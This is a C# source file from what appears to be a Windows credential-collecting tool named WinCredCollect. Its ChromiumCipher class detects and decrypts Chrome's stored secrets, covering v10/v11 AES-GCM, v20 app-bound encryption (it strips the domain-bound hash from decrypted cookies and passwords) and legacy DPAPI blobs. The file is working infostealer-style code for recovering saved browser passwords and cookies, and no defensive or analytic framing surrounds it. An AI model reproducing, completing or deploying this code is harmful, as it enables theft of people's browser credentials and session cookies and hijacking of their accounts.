using System;
using System.Text;

namespace WinCredCollect.Crypto
{
    public enum CipherVersion
    {
        Unknown,
        V10,
        V11,
        V20,
        Dpapi
    }

    public static class ChromiumCipher
    {
        private const int PrefixLen = 3;
        private const int GcmNonceSize = 12;
        private const int GcmTagSize = 16;

        public static CipherVersion Detect(byte[] ciphertext)
        {
            if (ciphertext == null || ciphertext.Length < PrefixLen) return CipherVersion.Unknown;
            var prefix = Encoding.ASCII.GetString(ciphertext, 0, PrefixLen);
            switch (prefix)
            {
                case "v10": return CipherVersion.V10;
                case "v11": return CipherVersion.V11;
                case "v20": return CipherVersion.V20;
                default:
                    // Pre-v80 DPAPI blob often starts with 0x01 0x00 0x00 0x00
                    if (ciphertext.Length > 4 && ciphertext[0] == 0x01 && ciphertext[1] == 0x00)
                        return CipherVersion.Dpapi;
                    return CipherVersion.Unknown;
            }
        }

        public static byte[] Decrypt(byte[] keyV10, byte[] keyV20, byte[] ciphertext)
        {
            if (ciphertext == null || ciphertext.Length == 0) return null;
            var version = Detect(ciphertext);
            switch (version)
            {
                case CipherVersion.V10:
                case CipherVersion.V11:
                    return DecryptGcm(keyV10, ciphertext);
                case CipherVersion.V20:
                    return DecryptGcm(keyV20, ciphertext);
                case CipherVersion.Dpapi:
                    return Dpapi.Unprotect(ciphertext);
                default:
                    return null;
            }
        }

        public static byte[] DecryptGcm(byte[] key, byte[] ciphertext)
        {
            if (key == null || key.Length == 0) return null;
            if (ciphertext == null || ciphertext.Length < PrefixLen + GcmNonceSize + GcmTagSize)
                return null;

            var version = Detect(ciphertext);
            var nonce = new byte[GcmNonceSize];
            Buffer.BlockCopy(ciphertext, PrefixLen, nonce, 0, GcmNonceSize);

            int ctLen = ciphertext.Length - PrefixLen - GcmNonceSize - GcmTagSize;
            if (ctLen < 0) return null;
            var ct = new byte[ctLen];
            Buffer.BlockCopy(ciphertext, PrefixLen + GcmNonceSize, ct, 0, ctLen);

            var tag = new byte[GcmTagSize];
            Buffer.BlockCopy(ciphertext, ciphertext.Length - GcmTagSize, tag, 0, GcmTagSize);

            try
            {
                var gcm = new AesGcmBCrypt();
                var plain = gcm.Decrypt(key, nonce, null, ct, tag);
                // Chrome v20 cookies/passwords prepend a 32-byte domain-bound hash
                if (version == CipherVersion.V20 && plain != null && plain.Length > 32)
                {
                    var trimmed = new byte[plain.Length - 32];
                    Buffer.BlockCopy(plain, 32, trimmed, 0, trimmed.Length);
                    return trimmed;
                }
                return plain;
            }
            catch
            {
                return null;
            }
        }
    }
}
